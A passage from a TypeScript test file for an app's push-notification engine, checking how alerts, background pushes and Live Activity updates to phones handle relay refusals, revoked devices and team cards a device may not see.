	assert.equal(sentOf("alert").length, 4, "still held hours later");
	state.devices[0]!.lastSeenAt = state.clock;
	later(1);
	assert.equal(sentOf("alert").length, 4, "the phone attached: what was held is not pushed");
	const next = need();
	pushes.needs([first, second, third, next]);
	assert.equal(sentOf("alert").length, 5, "what comes next is");
	// The relay has no push key: everything to the device held an hour, then what still waits goes.
	const waitingNow = [first, second, third];
	pushes.refused(sentOf("alert").at(-1)!.id, "no-such-answer");
	pushes.needs(waitingNow);
	later(MINUTE);
	assert.equal(sentOf("alert").length, 5, "an answer the engine does not know holds as later does; the item it was about no longer waits, and is not pushed again");
	const fourth = need();
	pushes.needs([...waitingNow, fourth]);
	assert.equal(sentOf("alert").length, 6);
	pushes.refused(sentOf("alert").at(-1)!.id, "unavailable");
	const fifthOne = need();
	pushes.needs([...waitingNow, fourth, fifthOne]);
	later(HOUR - 1);
	assert.equal(sentOf("alert").length, 6);
	later(1);
	assert.equal(sentOf("alert").length, 8, "the refused one and the one held");
	assert.equal(pushes.refused("p-unknown", "no-token"), false, "an id the engine does not know");
	// Not ready (pi² Remote not running): owed, and sent once it is.
	state.ready = false;
	const fifth = need();
	pushes.needs([...waitingNow, fourth, fifthOne, fifth]);
	assert.equal(sentOf("alert").length, 8);
	state.ready = true;
	later(30_000);
	assert.equal(sentOf("alert").length, 9);
	step("the relay's refusals: later a minute, no token until the phone attaches, no push key an hour; what still waits goes after; nothing while pi² Remote is not running");
}

{
	// The relay's clock (#915): a Live Activity's numbers refused for the Mac's clock are remembered, the Devices page
	// is told once while it lasts, the activity waits its minute and goes again, and a push of its own that goes
	// unanswered a minute clears it, once.
	const { state, pushes, later, sentOf } = world();
	const activity = Buffer.alloc(16, 11).toString("base64url");
	state.conversations.set(1, { projectId: "p1", chat: false });
	pushes.needs([]);
	pushes.follow("dev_a", { projectId: "p1", activity, on: true });
	pushes.runs(new Set([1]));
	const first = sentOf("activity")[0] as Extract<Push, { kind: "activity" }>;
	assert.equal(first.state.working, 1);
	assert.deepEqual(state.clocks, [], "nothing said before a refusal");
	assert.equal(pushes.refused(first.id, "clock"), true);
	assert.deepEqual(state.clocks, [true], "the Devices page is told once");
	// Held a minute, as `push-later` does, and then the fresh numbers go: the refusal is not the end of the activity.
	assert.deepEqual(pushes.set("dev_a", {}).follows.map((one) => one.activity), [activity], "still followed");
	const refusedAt = state.clock;
	later(MINUTE);
	const second = sentOf("activity")[1] as Extract<Push, { kind: "activity" }>;
	assert.deepEqual([second.event, second.state.working, second.state.at], ["update", 1, state.clock], "the fresh numbers a minute later");
	assert.ok(state.wakes.some((at) => at === refusedAt + MINUTE), "woken when the minute's hold ends");
	assert.deepEqual(state.clocks, [true], "not told again a minute later while the memory still stands");
	assert.equal(pushes.refused(second.id, "clock"), true);
	assert.deepEqual(state.clocks, [true], "a second refusal within the minute says nothing new");
	// The next push goes unanswered: a minute later the memory clears, and the page is told once.
	later(MINUTE);
	const third = sentOf("activity")[2] as Extract<Push, { kind: "activity" }>;
	assert.equal(third.state.at, state.clock);
	assert.deepEqual(state.clocks, [true], "still remembered while that push is unanswered");
	later(MINUTE);
	assert.deepEqual(state.clocks, [true, false], "cleared once one of its own pushes went unanswered, and told once");
	const fourth = pushes.refused(sentOf("activity").at(-1)!.id, "no-such-answer");
	assert.equal(fourth, true, "an answer the engine does not know holds as later does");
	assert.deepEqual(state.clocks, [true, false], "and says nothing of the clock");
	step("a Live Activity refused for the Mac's clock: the Devices page says so at once and once, the numbers go again a minute later, and a push of its own left unanswered clears it once");
}

{
	// What is followed can end while the clock stays wrong: then no activity push is ever asked again to settle it, so the
	// refusal is forgotten ten minutes after the last one (#915).
	const { state, pushes, later, sentOf } = world();
	const activity = Buffer.alloc(16, 12).toString("base64url");
	state.conversations.set(1, { projectId: "p1", chat: false });
	pushes.needs([]);
	pushes.follow("dev_a", { projectId: "p1", activity, on: true });
	pushes.runs(new Set([1]));
	assert.equal(pushes.refused(sentOf("activity")[0]!.id, "clock"), true);
	assert.deepEqual(state.clocks, [true]);
	// The phone ends its Live Activity: nothing is followed, so nothing will ask for its numbers again.
	pushes.follow("dev_a", { projectId: "p1", activity, on: false });
	later(9 * MINUTE);
	assert.deepEqual(state.clocks, [true], "still set nine minutes after the last refusal");
	assert.ok(state.wakes.some((at) => at === state.clock + MINUTE), "and woken for the tenth");
	later(MINUTE);
	assert.deepEqual(state.clocks, [true, false], "forgotten ten minutes after the last refusal, and told once");
	step("a clock refusal nothing follows any more is forgotten ten minutes after the last one, and told once");
}

{
	// pi² Remote's own too-large and malformed (#914): that one push is dropped, said in the log by its id, and nothing
	// else is held back; it is not asked for again a minute later.
	const logged: string[] = [];
	const { state, pushes: dropping } = world({ log: (text) => logged.push(text) });
	dropping.needs([]);
	for (const why of ["too-large", "malformed"]) {
		const before = state.sent.length;
		const first = need();
		dropping.needs([first]);
		const asked = state.sent.at(-1)!;
		assert.equal(state.sent.length, before + 1);
		assert.equal(dropping.refused(asked.id, why), true);
		assert.ok(logged.at(-1)!.includes(asked.id) && logged.at(-1)!.includes(why) && !logged.at(-1)!.includes(first.id), logged.at(-1)!);
		const second = need();
		dropping.needs([first, second]);
		assert.equal((state.sent.at(-1) as Extract<Push, { kind: "alert" }>).body.need, second.id, `the next goes at once after ${why}`);
		state.clock += 2 * MINUTE;
		dropping.flush();
		assert.equal(state.sent.length, before + 2, `the dropped one is not asked for again after ${why}`);
		dropping.needs([]);
		state.clock += GONE_TOGETHER_MS;
		dropping.flush();
		const gone = state.sent.at(-1) as Extract<Push, { kind: "background" }>;
		assert.deepEqual(gone.body.needs, [second.id], "and the item it was about, never told, is not named as gone");
	}
	step("a push pi² Remote refuses as too-large or malformed is dropped alone, logged by its id, and not asked for again");
}

{
	// No token, found by an alert, holds the background pushes too, as 7.1's table says; until the phone attaches.
	const { state, pushes, later, sentOf } = world();
	pushes.needs([]);
	const one = need();
	const two = need();
	pushes.needs([one, two]);
	pushes.refused(sentOf("alert")[0]!.id, "no-token");
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.equal(sentOf("background").length, 0, "nothing named gone while there is no token");
	state.devices[0]!.lastSeenAt = state.clock;
	const three = need();
	pushes.needs([three]);
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.equal(sentOf("background").length, 1, "after the attach, again");
	step("no token holds a device's alerts and background pushes alike, until it attaches");
}

{
	// An item that goes before a device's turn comes, in a flush later than the one that made the body for another: still
	// not sent, and never the other device's body (#905). A body is kept for one `flush` only.
	const { state, pushes, later, sentOf } = world({ devices: ["dev_a", "dev_b"] });
	pushes.needs([]);
	const first = need();
	pushes.needs([first]);
	assert.equal((sentOf("alert", "dev_b")[0] as Extract<Push, { kind: "alert" }>).body.need, first.id, "both are told of the first");
	// No token for dev_b: its alerts wait until its phone attaches.
	pushes.refused(sentOf("alert", "dev_b")[0]!.id, "no-token");
	const second = need();
	pushes.needs([first, second]);
	assert.equal(sentOf("alert", "dev_a").length, 2, "the device that can be pushed gets the second at once");
	assert.equal(sentOf("alert", "dev_b").length, 1, "and the held one waits its turn");
	// Answered before that turn: the item is gone, and the later flush sends nothing.
	pushes.needs([first]);
	state.devices[1]!.lastSeenAt = state.clock + 1;
	later(1);
	assert.equal(sentOf("alert", "dev_b").length, 1, "an item gone by a device's later turn is not sent, and no earlier body is used for it");
	step("an alert whose item is gone by a device's later turn is not sent, and a body made for another device is not used for it");
}

{
	// Revoked: its settings and Live Activities go at once, stored without it.
	const { state, pushes } = world({ devices: ["dev_a", "dev_b"] });
	pushes.set("dev_a", { needs: false });
	pushes.set("dev_b", { limits: false });
	pushes.follow("dev_a", { projectId: "p1", activity: Buffer.alloc(16, 1).toString("base64url"), on: true });
	assert.deepEqual(Object.keys(state.saved).sort(), ["dev_a", "dev_b"]);
	pushes.forget("dev_a");
	assert.deepEqual(Object.keys(state.saved), ["dev_b"], "dropped from what is stored");
	assert.deepEqual(pushes.set("dev_a", {}), { needs: true, limits: true, answers: true, quiet: [], follows: [] }, "and from memory");
	step("a revoked device's settings and Live Activities are dropped at once");
}

{
	// And its pushes awaiting the relay's answer: a late refusal for one is of an id the engine no longer knows.
	const { pushes, sentOf } = world({ devices: ["dev_a", "dev_b"] });
	pushes.needs([]);
	pushes.needs([need()]);
	const [mine, theirs] = [sentOf("alert", "dev_a")[0]!, sentOf("alert", "dev_b")[0]!];
	pushes.forget("dev_a");
	assert.equal(pushes.refused(mine.id, "token-dead"), false, "the revoked device's push is forgotten");
	assert.equal(pushes.refused(theirs.id, "push-later"), true, "another device's is not");
	step("a revoked device's pushes awaiting the relay's answer are forgotten with it");
}

{
	// Nothing is chosen before the stored settings are read: what comes meanwhile waits, and a limit is chosen once they are.
	const sent: Push[] = [];
	let clock = 5_000;
	const parts: PushParts = {
		now: () => clock,
		devices: () => [{ id: "dev_a", suspendedAt: null, lastSeenAt: 0 }],
		ready: () => true,
		send: (push) => sent.push(push),
		wake: () => {},
		saved: () => {},
		projectName: () => "Pi Squared",
		needSeen: () => true,
		approvalHidden: () => false,
		conversation: () => undefined,
		sideChat: () => false,
		orchestrator: () => undefined,
	};
	const pushes = new Pushes(parts);
	pushes.needs([]);
	pushes.needs([need()]);
	clock += 1;
	pushes.limits([{ id: "x", name: "X", plan: null, label: "", stage: "reached", reachedAt: clock, runs: [{ conversationId: 1, rootConversationId: 1 }] }]);
	assert.equal(sent.length, 0, "nothing chosen with every switch at its default");
	pushes.load({ dev_a: { needs: true, limits: false, answers: true, quiet: [], follows: [] } });
	assert.equal(sent.length, 0, "once read: this device turned limits off, and the need came before they were read");
	const other = new Pushes(parts);
	other.limits([{ id: "y", name: "Y", plan: null, label: "", stage: "reached", reachedAt: clock, runs: [{ conversationId: 1, rootConversationId: 1 }] }]);
	other.load({});
	assert.equal(sent.length, 1, "with limits on, the limit goes once the settings are read");
	step("nothing is chosen before the stored settings are read");
}

{
	// Nothing for a device revoked or suspended.
	const { state, pushes, sentOf } = world({ devices: ["dev_a", "dev_b"] });
	pushes.needs([]);
	state.devices[1]!.suspendedAt = state.clock;
	state.devices.shift();
	pushes.needs([need()]);
	pushes.limits([{ id: "x", name: "X", plan: null, label: "", stage: "reached", reachedAt: state.clock + 1, runs: [{ conversationId: 1, rootConversationId: 1 }] }]);
	assert.equal(state.sent.length, 0, "dev_a revoked (gone from the list) and dev_b suspended: nothing");
	state.devices[0]!.suspendedAt = null;
	pushes.flush();
	assert.equal(sentOf("alert", "dev_b").length, 0, "and what came while it was suspended is not sent once it is resumed");
	step("nothing is pushed to a device revoked or suspended");
}

// ---- What a device is not sent of Needs you (projects.md 15.13, 3.9's device proof)
//
// A held assignment's limit card on a team list a device may not see is left out of the `needs` event a device is sent;
// the pushes ask the same projection (`needSeen`), and never alert, count or name as gone what it leaves out.

const heldCard = (fields: Record<string, unknown> = {}) =>
	need({ kind: "limit", tool: undefined, arguments: undefined, question: undefined, answers: undefined, blocking: false, start: { title: "Hidden lead", task: "Secret plan", list: "pi2:t-hidden" }, limit: {}, ...fields });

{
	// Hidden and visible, and what cannot be told; the Mac's items are never changed.
	const { state, pushes, sentOf } = world({ devices: ["dev_a", "dev_b"] });
	pushes.needs([]);
	const hidden = heldCard();
	const unresolved = heldCard();
	const shown = heldCard({ start: { title: "Docs", task: "Write", list: "pi2:t-seen" } });
	state.unseen.add(hidden.id);
	state.unresolved.add(unresolved.id);
	const items = [hidden, unresolved, shown].map((item) => structuredClone(item));
	const deepFreeze = (value: unknown): void => {
		if (typeof value !== "object" || value === null) return;
		for (const inner of Object.values(value)) deepFreeze(inner);
		Object.freeze(value);
	};
	for (const item of items) deepFreeze(item);
	pushes.needs(items);
	for (const device of ["dev_a", "dev_b"]) {
		assert.deepEqual(sentOf("alert", device).map((push) => (push as Extract<Push, { kind: "alert" }>).body.need), [shown.id], `${device}: the visible card alone`);
	}
	assert.ok(!JSON.stringify(state.sent).includes("Secret plan") && !JSON.stringify(state.sent).includes(hidden.id), "nothing of the hidden card, nor its id");
	assert.deepEqual(items, [hidden, unresolved, shown], "the Mac's items as they were (frozen, so any change would have thrown)");
	// Gone: the hidden and the unresolved were never told of, so their going is named to nobody.
	pushes.needs([shown]);
	pushes.flush();
	state.clock += GONE_TOGETHER_MS;
	pushes.flush();
	assert.equal(sentOf("background").length, 0, "no background push for items never told of");
	pushes.needs([]);
	state.clock += GONE_TOGETHER_MS;
	pushes.flush();
	assert.deepEqual((sentOf("background")[0] as Extract<Push, { kind: "background" }>).body.needs, [shown.id], "the visible one's going is named");
	step("a card a device is not sent, or whose seeing cannot be told, is never alerted nor named as gone, and the Mac's items are not changed");
}

{
	// Visibility changed after the alert was owed, before it went: asked again at emission, and nothing new once it is seen again.
	const { state, pushes, sentOf } = world();
	pushes.needs([]);
	state.ready = false;
	const card = heldCard();
	pushes.needs([card]);
	state.unseen.add(card.id);
	state.ready = true;
	pushes.flush();
	assert.equal(sentOf("alert").length, 0, "hidden before it went: not sent");
	state.unseen.delete(card.id);
	pushes.needs([card]);
	pushes.flush();
	assert.equal(sentOf("alert").length, 0, "seen again: no alert, being seen is no new item");
	// One hidden as it comes, seen afterwards: never alerted.
	const later = heldCard();
	state.unseen.add(later.id);
	pushes.needs([card, later]);
	state.unseen.delete(later.id);
	pushes.needs([card, later]);
	pushes.flush();
	assert.equal(sentOf("alert").length, 0, "gaining visibility makes no alert");
	// Hidden once its alert went: it was delivered, so its going is still named, for the phone to take it away.
	const told = heldCard();
	pushes.needs([card, later, told]);
	assert.deepEqual(sentOf("alert").map((push) => (push as Extract<Push, { kind: "alert" }>).body.need), [told.id]);
	state.unseen.add(told.id);
	pushes.needs([card, later]);
	state.clock += GONE_TOGETHER_MS;
	pushes.flush();
	assert.deepEqual(sentOf("background").map((push) => (push as Extract<Push, { kind: "background" }>).body.needs), [[told.id]], "a delivered alert is still taken away, and only it");
	step("visibility is asked again as an alert goes: hidden meanwhile, not sent; seen afterwards, no new alert; a delivered one still taken away");
}

{
	// A retry after a hold: owed again, asked again, and an item hidden meanwhile is neither sent nor named as gone.
	const { state, pushes, later, sentOf } = world();
	pushes.needs([]);
	const card = heldCard();
	const other = heldCard({ start: { title: "Docs", task: "Write", list: "pi2:t-seen" } });
	pushes.needs([card, other]);
	const [first, second] = sentOf("alert");
	assert.equal(pushes.refused(first!.id, "push-later"), true);
	assert.equal(pushes.refused(second!.id, "push-later"), true);
	state.unseen.add(card.id);
	later(MINUTE);
	assert.deepEqual(sentOf("alert").slice(2).map((push) => (push as Extract<Push, { kind: "alert" }>).body.need), [other.id], "the hold over: the visible one again, the hidden one not");
	state.unseen.delete(card.id);
	later(MINUTE);
	assert.equal(sentOf("alert").length, 3, "and not once it is seen again");
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.deepEqual(sentOf("background").map((push) => (push as Extract<Push, { kind: "background" }>).body.needs), [[other.id]], "the refused alert never reached the phone: its item is not named as gone");
	step("a retry after a hold asks again whether the item is seen, and one hidden meanwhile is neither sent nor named as gone");
}

/** The needs each background push to `device` named, in order. */
const goneNamed = (pushes: Push[]) => pushes.map((push) => [...(push as Extract<Push, { kind: "background" }>).body.needs].sort());

{
	// A refused alert reached no phone: its item is no longer told, whatever comes first, the refusal or the item's going.
	// Refused while seen, then hidden and withdrawn before any other look: needs([]) names the gone before the owed
	// alert is asked again, and finds it missing, not hidden.
	const { state, pushes, later, sentOf } = world({ devices: ["dev_a", "dev_b"] });
	pushes.needs([]);
	const card = heldCard();
	const other = need();
	pushes.needs([card, other]);
	const refusedAlert = sentOf("alert", "dev_a").find((push) => (push as Extract<Push, { kind: "alert" }>).body.need === card.id)!;
	assert.equal(pushes.refused(refusedAlert.id, "push-later"), true);
	state.unseen.add(card.id);
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.deepEqual(goneNamed(sentOf("background", "dev_a")), [[other.id]], "refusal first: the refused card is not named to dev_a, the other card in its batch is");
	assert.deepEqual(goneNamed(sentOf("background", "dev_b")), [[card.id, other.id].sort()], "dev_b, whose alert went, is told both have gone");
	later(HOUR);
	assert.ok(!JSON.stringify(sentOf("alert", "dev_a").slice(2)).includes(card.id) && !JSON.stringify(sentOf("background", "dev_a")).includes(card.id), "nor ever after");
	step("an alert refused, then its item hidden and withdrawn before any other look: its id is not named as gone to that device");
}

{
	// The item's going first, the refusal while the gone push still waits its moment: taken out of that batch alone.
	const { pushes, later, sentOf } = world({ devices: ["dev_a", "dev_b"] });
	pushes.needs([]);
	const card = heldCard();
	const other = need();
	pushes.needs([card, other]);
	const refusedAlert = sentOf("alert", "dev_a").find((push) => (push as Extract<Push, { kind: "alert" }>).body.need === card.id)!;
	pushes.needs([]);
	assert.equal(sentOf("background").length, 0, "the gone batch waits");
	assert.equal(pushes.refused(refusedAlert.id, "push-later"), true);
	later(GONE_TOGETHER_MS);
	assert.deepEqual(goneNamed(sentOf("background", "dev_a")), [[other.id]], "removal first: the refused card is taken out of dev_a's batch, the other kept");
	assert.deepEqual(goneNamed(sentOf("background", "dev_b")), [[card.id, other.id].sort()], "dev_b's batch as it was");
	step("an alert refused while its item's gone push waits: taken out of that device's batch alone");
}

{
	// A refusal that comes after the gone push went: that push is not called back, but if it is refused in turn, the
	// refused alert's item is not named again when it is.
	const { pushes, later, sentOf } = world();
	pushes.needs([]);
	const card = need();
	const other = need();
	pushes.needs([card, other]);
	const refusedAlert = sentOf("alert").find((push) => (push as Extract<Push, { kind: "alert" }>).body.need === card.id)!;
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	const [gone] = sentOf("background");
	assert.deepEqual(goneNamed([gone!]), [[card.id, other.id].sort()], "already handed on with both");
	assert.equal(pushes.refused(refusedAlert.id, "push-later"), true);
	assert.equal(pushes.refused(gone!.id, "push-later"), true);
	later(MINUTE);
	assert.deepEqual(goneNamed(sentOf("background").slice(1)), [[other.id]], "named again after its hold: the other alone");
	step("a gone push refused after an alert it named was refused names that item no more");
}

{
	// The same with one card: the refused alert's item was all the gone push named, so its refusal leaves nothing to name,
	// and no empty gone push goes when the hold ends. The hold itself stands, and a later item's going is named as ever.
	const { pushes, later, sentOf } = world();
	pushes.needs([]);
	const card = need();
	pushes.needs([card]);
	const [refusedAlert] = sentOf("alert");
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	const [gone] = sentOf("background");
	assert.deepEqual(goneNamed([gone!]), [[card.id]], "already handed on with the card");
	assert.equal(pushes.refused(refusedAlert!.id, "push-later"), true);
	assert.equal(pushes.refused(gone!.id, "push-later"), true);
	later(MINUTE);
	assert.equal(sentOf("background").length, 1, "nothing left to name: no empty gone push once the hold ends");
	later(HOUR);
	assert.equal(sentOf("background").length, 1, "nor ever after");
	const next = need();
	pushes.needs([next]);
	assert.equal(sentOf("alert").length, 2, "a new card's alert goes");
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.deepEqual(goneNamed(sentOf("background").slice(1)), [[next.id]], "and its going is named");
	step("a gone push of one card refused after that card's alert was refused sends no empty gone push");
}

{
	// A retry that goes counts as told again; and a hold until the phone attaches keeps its own rule.
	const { state, pushes, later, sentOf } = world();
	pushes.needs([]);
	const card = need();
	pushes.needs([card]);
	assert.equal(pushes.refused(sentOf("alert")[0]!.id, "push-later"), true);
	later(MINUTE);
	assert.equal(sentOf("alert").length, 2, "sent again once the hold ends");
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.deepEqual(goneNamed(sentOf("background")), [[card.id]], "the retry went, so its item's going is named");
	const held = need();
	pushes.needs([held]);
	assert.equal(pushes.refused(sentOf("alert").at(-1)!.id, "no-token"), true);
	state.devices[0]!.lastSeenAt = state.clock + 1;
	later(MINUTE);
	assert.equal(sentOf("alert").length, 3, "held until the phone attaches, then dropped, as before");
	pushes.needs([]);
	later(GONE_TOGETHER_MS);
	assert.equal(sentOf("background").length, 1, "and, never delivered, its going is not named");
	step("a refused alert sent again counts as told again; one held until the phone attaches and dropped is never named as gone");
}

{
	// Counts: a Live Activity's `needs` counts only what a device is sent.
	const { state, pushes, later, sentOf } = world();
	const activity = Buffer.alloc(16, 5).toString("base64url");
	state.conversations.set(1, { projectId: "p1", chat: false });
	pushes.needs([]);
	pushes.runs(new Set([1]));
	pushes.follow("dev_a", { projectId: "p1", activity, on: true });
	const hidden = heldCard();
	state.unseen.add(hidden.id);
	const unresolved = heldCard();
	state.unresolved.add(unresolved.id);
	pushes.needs([hidden, unresolved, need()]);
	later(ACTIVITY_EVERY_MS);
	const { working, needs, finished } = (sentOf("activity").at(-1) as Extract<Push, { kind: "activity" }>).state;
	assert.deepEqual({ working, needs, finished }, { working: 1, needs: 1, finished: 0 }, "the visible need alone");
	// Only hidden cards left, nothing working: idle as the phone sees it, so the activity ends.
	pushes.needs([hidden, unresolved]);
	pushes.runs(new Set());
	later(ACTIVITY_EVERY_MS);
	later(IDLE_FOR_MS);
	const end = sentOf("activity").at(-1) as Extract<Push, { kind: "activity" }>;
	assert.deepEqual([end.event, end.state.working, end.state.needs], ["end", 0, 0], "hidden cards neither counted nor keeping it going");
	step("a Live Activity counts only the items a device is sent");
}

{
	// The engine's own predicate is the `needs` projection's, and reads the item without changing it.
	const items = [heldCard({ projectId: "p-none" }), heldCard({ start: { title: "Mine" } }), need()];
	const before = structuredClone(items);
	const projected: Record<string, unknown> = { event: "needs", items: structuredClone(items) };
	teamsFieldsForDevice(projected);
	const kept = new Set((projected.items as NeedItem[]).map((item) => item.id));
	assert.deepEqual(items.map((item) => deviceSeesNeedItem(item)), items.map((item) => kept.has(item.id)), "the same as the projection keeps");
	assert.deepEqual(items.map((item) => deviceSeesNeedItem(item)), [false, true, true], "a team list that cannot be resolved is not seen");
	assert.deepEqual(items, before, "the items unchanged");
	step("deviceSeesNeedItem is the needs projection's own rule, and changes nothing");
}

// ---- Live Activities

{
	const { state, pushes, later, sentOf } = world();
	const activity = Buffer.alloc(16, 7).toString("base64url");
	const other = Buffer.alloc(16, 9).toString("base64url");
	for (let id = 1; id <= 6; id++) state.conversations.set(id, { projectId: id <= 4 ? "p1" : "p2", chat: id === 4 });
	pushes.needs([]);
	pushes.runs(new Set([1, 2, 4]));
	assert.deepEqual(pushes.follow("dev_a", { projectId: "p1", activity, on: true }).follows, [{ projectId: "p1", activity }]);
	assert.deepEqual(state.saved.dev_a?.follows.map((one) => one.activity), [activity], "stored");
	pushes.flush();
	assert.equal(sentOf("activity").length, 0, "nothing until the numbers change");
	// A run ends: sent at once, the numbers alone, `at` the engine's clock.
	pushes.runs(new Set([1, 4]));
	const firstUpdate = sentOf("activity")[0] as Extract<Push, { kind: "activity" }>;
	assert.deepEqual(firstUpdate, { id: firstUpdate.id, device: "dev_a", kind: "activity", activity, event: "update", state: { working: 1, needs: 0, finished: 1, at: state.clock } }, "chat mode's run (4) not counted, the one ended counted as finished");
	// More changes within the minute: one push at its end, with the latest numbers.
	const waiting = need({ projectId: "p1" });
	pushes.needs([waiting, need({ projectId: "p2" })]);
	pushes.runs(new Set([1, 3, 5]));
	pushes.runs(new Set([1, 3, 5, 6]));
	assert.equal(sentOf("activity").length, 1, "at most one a minute");
	assert.ok(state.wakes.includes(state.clock - 0 + ACTIVITY_EVERY_MS) || state.wakes.some((at) => at <= state.clock + ACTIVITY_EVERY_MS && at > state.clock), "woken at the minute");
	later(ACTIVITY_EVERY_MS);
	assert.deepEqual((sentOf("activity")[1] as Extract<Push, { kind: "activity" }>).state, { working: 2, needs: 1, finished: 1, at: state.clock }, "the latest numbers, another project's not counted");
	// Idle: ended once idle IDLE_FOR_MS and a minute since the last, then followed no more.
	pushes.needs([]);
	pushes.runs(new Set([5]));
	later(1);
	assert.equal(sentOf("activity").length, 2, "not at once");
	later(ACTIVITY_EVERY_MS);
	const end = sentOf("activity")[2] as Extract<Push, { kind: "activity" }>;
	assert.deepEqual([end.event, end.state.working, end.state.needs, end.state.finished], ["end", 0, 0, 3]);
	assert.deepEqual(pushes.set("dev_a", {}).follows, [], "an ended activity is followed no more");
	// A moment idle between two runs ends nothing.
	pushes.follow("dev_a", { projectId: "p1", activity: other, on: true });
	pushes.runs(new Set([1]));
	later(ACTIVITY_EVERY_MS);
	const count = sentOf("activity").length;
	pushes.runs(new Set());
	later(IDLE_FOR_MS - 1);
	pushes.runs(new Set([2]));
	later(ACTIVITY_EVERY_MS);
	assert.ok(sentOf("activity").slice(count).every((push) => (push as Extract<Push, { kind: "activity" }>).event === "update"), "no end for a moment idle");
	// Token dead: the activity is over, followed no more.
	pushes.runs(new Set([2, 3]));
	later(ACTIVITY_EVERY_MS);
	pushes.refused(sentOf("activity").at(-1)!.id, "token-dead");
	assert.deepEqual(pushes.set("dev_a", {}).follows, []);
	step("a followed project's Live Activity: its numbers counted as the phone counts them, at most once a minute and the latest, ended once idle, and dropped when its token is dead");
}

{
	const { state, pushes, later, sentOf } = world();
	const id = (n: number) => Buffer.alloc(16, n).toString("base64url");
	pushes.needs([]);
	pushes.runs(new Set());
	for (const bad of [{ projectId: "p1", activity: "short", on: true }, { projectId: "p1", activity: `${id(1).slice(0, 21)}B`, on: true }, { projectId: "nope", activity: id(1), on: true }, { projectId: "p1", activity: id(1), on: "yes" }, { projectId: "p1", activity: id(1), on: true, extra: 1 }]) {
		assert.throws(() => pushes.follow("dev_a", bad), Error, JSON.stringify(bad));
	}
	// One activity a project: a new one replaces the one before.
	pushes.follow("dev_a", { projectId: "p1", activity: id(1), on: true });
	pushes.follow("dev_a", { projectId: "p1", activity: id(2), on: true });
	assert.deepEqual(pushes.set("dev_a", {}).follows, [{ projectId: "p1", activity: id(2) }]);
	pushes.follow("dev_a", { projectId: "p1", activity: id(2), on: false });
	assert.deepEqual(pushes.set("dev_a", {}).follows, []);
	// At most MAX_FOLLOWS.
	const many = world();
	for (let n = 1; n <= MAX_FOLLOWS; n++) many.pushes.follow("dev_a", { projectId: `p${n}`, activity: id(n), on: true });
	assert.throws(() => many.pushes.follow("dev_a", { projectId: `p${MAX_FOLLOWS + 1}`, activity: id(MAX_FOLLOWS + 1), on: true }), /at most 5 projects/);
	assert.equal(many.pushes.set("dev_a", {}).follows.length, MAX_FOLLOWS);
	// Forgotten after FOLLOW_KEPT_MS.
	pushes.follow("dev_a", { projectId: "p1", activity: id(3), on: true });
	later(FOLLOW_KEPT_MS);
	assert.deepEqual(pushes.set("dev_a", {}).follows, [], "forgotten after 12 hours");
	// No token for an activity holds that activity alone, until the phone attaches or follows it again.
	state.conversations.set(1, { projectId: "p1", chat: false });
	state.conversations.set(2, { projectId: "p2", chat: false });
	pushes.follow("dev_a", { projectId: "p1", activity: id(4), on: true });
	pushes.follow("dev_a", { projectId: "p2", activity: id(5), on: true });
	pushes.runs(new Set([1, 2]));
	const two = sentOf("activity").slice(-2) as Extract<Push, { kind: "activity" }>[];
	assert.deepEqual(two.map((push) => push.activity).sort(), [id(4), id(5)].sort());
	pushes.refused(two.find((push) => push.activity === id(4))!.id, "no-token");
	pushes.runs(new Set());
	later(ACTIVITY_EVERY_MS + IDLE_FOR_MS);
	assert.deepEqual(sentOf("activity").slice(-1).map((push) => (push as Extract<Push, { kind: "activity" }>).activity), [id(5)], "the other activity goes on");
	// The bound an hour: many followed projects share the device's HOURLY.activity.
	assert.ok(HOURLY.activity < 60, "under the relay's 60 a device an hour");
	step("Live Activities: the activity's id checked, one a project, at most a few, forgotten after 12 hours, and no token for one holds that one alone");
}

{
	// Counts are whole numbers within the relay's bound.
	const { state, pushes, sentOf } = world();
	const activity = Buffer.alloc(16, 3).toString("base64url");
	pushes.needs([]);
	const ids = Array.from({ length: 120 }, (_, i) => i + 100);
	for (const id of ids) state.conversations.set(id, { projectId: "p1", chat: false });
	pushes.runs(new Set());
	pushes.follow("dev_a", { projectId: "p1", activity, on: true });
	pushes.runs(new Set(ids));
	const pushed = sentOf("activity")[0] as Extract<Push, { kind: "activity" }>;
	assert.deepEqual(Object.keys(pushed.state).sort(), ["at", "finished", "needs", "working"], "exactly these members: never a name or any text");
	assert.ok(Object.values(pushed.state).every((value) => Number.isSafeInteger(value) && value >= 0));
	assert.equal(pushed.state.working, 120);
	step("a Live Activity's push is numbers only, whole and within the relay's bound");
}

// What is masked is never left unmasked by a body built from a copy without a prototype.
{
	const body: AlertBody = needAlert(need(), false, "Pi Squared", 5);
	assert.equal(Object.getPrototypeOf(body), Object.prototype);
	assert.equal(JSON.stringify(body), JSON.stringify(JSON.parse(JSON.stringify(body))));
}

// The app puts an approval in words for the same tools SHOWN_IN_WORDS does: the two name each other in comments only,
// so this holds them together (#1046), the way devices.ts holds the phone's longest line to the engine's.
{
	const table: Record<string, string> = {
		"targetApp != nil": "computer",
		isBrowser: "browser",
		isSchedule: "schedule_task",
		isWorktree: "delegate",
	};
	const source = readFileSync(new URL("../../app/Sources/pi2/InboxViews.swift", import.meta.url), "utf8");
	const lines = source.split("\n").filter((line) => /private var inWords: Bool \{ (.+) \}/.test(line));
	assert.equal(lines.length, 1, "InboxViews.swift no longer has inWords on one line: see #1046");
	const inside = lines[0].match(/private var inWords: Bool \{ (.+) \}/)![1];
	const tools = inside.split("||").map((term) => {
		const tool = table[term.trim()];
		assert.ok(tool, `inWords has a term this test does not know: ${term.trim()}. Add its tool to SHOWN_IN_WORDS (engine/src/pushes.ts) and to this table.`);
		return tool;
	});
	assert.deepEqual(tools.sort(), [...SHOWN_IN_WORDS].sort(), "SHOWN_IN_WORDS and the app's InboxCard.inWords name different tools: change the two together");
	step("SHOWN_IN_WORDS names the same tools as the app's InboxCard.inWords, read from InboxViews.swift");
}

// ---- Chosen after the app's own event has gone out (#905)
//
// The watcher runs inside `broadcast` (clients.ts), before the event is written to the apps: choosing the pushes there
// made every app's event, and the Mac's own, wait on work done for the phones, once for each phone. So the watcher only
